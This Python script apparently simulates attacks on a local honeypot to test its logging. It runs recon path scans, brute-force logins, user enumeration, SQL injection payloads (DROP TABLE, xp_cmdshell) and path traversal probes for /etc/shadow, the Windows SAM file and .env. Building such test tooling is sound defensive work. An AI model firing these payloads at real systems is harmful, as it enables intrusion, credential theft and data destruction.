"""Synthetic attacker. Hits the running honeypot with realistic attack patterns
to validate logging and generate demo data for the dashboard.

Run:
    python -m attacker_sim.run
or:
    python -m attacker_sim.run --target http://localhost:8000 --rounds 3
"""
from __future__ import annotations

import argparse
import random
import time

import httpx

# ────────── attack pattern libraries ──────────
COMMON_USERS = ["admin", "root", "administrator", "test", "guest", "user", "manager",
                "support", "service", "oracle", "sa", "postgres", "tomcat", "ubuntu"]
COMMON_PASSWORDS = ["password", "admin", "123456", "password123", "admin123",
                    "root", "letmein", "Welcome1", "P@ssw0rd", "qwerty"]
SQLI_PAYLOADS = [
    "' OR '1'='1",
    "admin' --",
    "1; DROP TABLE users--",
    "' UNION SELECT username, password FROM users--",
    "1' AND SLEEP(5)--",
    "; EXEC xp_cmdshell('whoami')--",
]
TRAVERSAL_PAYLOADS = [
    "/etc/passwd",
    "/etc/shadow",
    "../../../etc/passwd",
    "..\\..\\..\\windows\\system32\\config\\sam",
    ".env",
    ".git/config",
    "backup.sql",
    "../../../var/log/auth.log",
]
RECON_PATHS = [
    "/.env", "/admin", "/admin/login", "/wp-admin", "/phpmyadmin",
    "/api", "/api/v1", "/api/v2", "/swagger", "/swagger.json",
    "/api/docs", "/.git/HEAD", "/server-status", "/.well-known/security.txt",
    "/robots.txt", "/sitemap.xml", "/health", "/metrics", "/actuator/health",
    "/api/users", "/api/users/admin", "/api/users/1",
]
USER_AGENTS = [
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36",
    "sqlmap/1.7",
    "Nmap NSE",
    "ZAP/2.14",
    "Mozilla/5.0 (compatible; nmap/7.94)",
    "Burp Suite Professional",
    "curl/8.5.0",
    "python-requests/2.31.0",
]


def _client(target: str) -> httpx.Client:
    ua = random.choice(USER_AGENTS)
    return httpx.Client(base_url=target, timeout=120, headers={"User-Agent": ua})


def recon_scan(target: str) -> int:
    """Hit common admin/recon paths."""
    print(f"  [recon] scanning {len(RECON_PATHS)} common paths...")
    hits = 0
    with _client(target) as c:
        for path in RECON_PATHS:
            try:
                r = c.get(path)
                hits += 1
            except Exception:
                pass
            time.sleep(0.1)
    return hits


def brute_force_login(target: str, attempts: int = 15) -> int:
    """Try a bunch of username/password combos."""
    print(f"  [brute-force] {attempts} login attempts...")
    hits = 0
    with _client(target) as c:
        for _ in range(attempts):
            u = random.choice(COMMON_USERS)
            p = random.choice(COMMON_PASSWORDS)
            try:
                c.post("/login", data={"username": u, "password": p})
                hits += 1
            except Exception:
                pass
            time.sleep(0.15)
    return hits


def sql_injection(target: str) -> int:
    """Probe /db/query and /login with SQL injection payloads."""
    print(f"  [sqli] {len(SQLI_PAYLOADS) * 2} injection probes...")
    hits = 0
    with _client(target) as c:
        for payload in SQLI_PAYLOADS:
            try:
                c.post("/db/query", data={"query": payload})
                hits += 1
            except Exception:
                pass
            try:
                c.post("/login", data={"username": payload, "password": "x"})
                hits += 1
            except Exception:
                pass
            time.sleep(0.1)
    return hits


def directory_traversal(target: str) -> int:
    """Try /files/* with LFI-style paths."""
    print(f"  [traversal] {len(TRAVERSAL_PAYLOADS)} LFI probes...")
    hits = 0
    with _client(target) as c:
        for payload in TRAVERSAL_PAYLOADS:
            try:
                c.get(f"/files/{payload}")
                hits += 1
            except Exception:
                pass
            time.sleep(0.1)
    return hits


def user_enumeration(target: str) -> int:
    """Enumerate /api/users/<name> for common usernames."""
    print(f"  [user-enum] {len(COMMON_USERS)} username lookups...")
    hits = 0
    with _client(target) as c:
        for u in COMMON_USERS:
            try:
                c.get(f"/api/users/{u}")
                hits += 1
            except Exception:
                pass
            time.sleep(0.1)
    return hits


def main():
    p = argparse.ArgumentParser()
    p.add_argument("--target", default="http://localhost:8000",
                   help="honeypot URL")
    p.add_argument("--rounds", type=int, default=1,
                   help="how many full rounds to run")
    p.add_argument("--only", choices=["recon", "brute", "sqli", "traversal", "userenum"],
                   help="run only one pattern (default: all)")
    args = p.parse_args()

    print(f"target: {args.target}")
    print(f"rounds: {args.rounds}")
    print()

    patterns = {
        "recon":     recon_scan,
        "brute":     brute_force_login,
        "sqli":      sql_injection,
        "traversal": directory_traversal,
        "userenum":  user_enumeration,
    }
    selected = [args.only] if args.only else list(patterns.keys())

    total = 0
    start = time.time()
    for round_n in range(1, args.rounds + 1):
        print(f"---  round {round_n}/{args.rounds}  ---")
        for name in selected:
            try:
                hits = patterns[name](args.target)
                total += hits
            except Exception as e:
                print(f"  [{name}] error: {e}")

    elapsed = int(time.time() - start)
    print()
    print(f"Done. {total} requests sent in {elapsed}s")
    print(f"Check the honeypot logs: ~/learning-projects/2026-05-13-ai-honeypot/logs/")


if __name__ == "__main__":
    main()
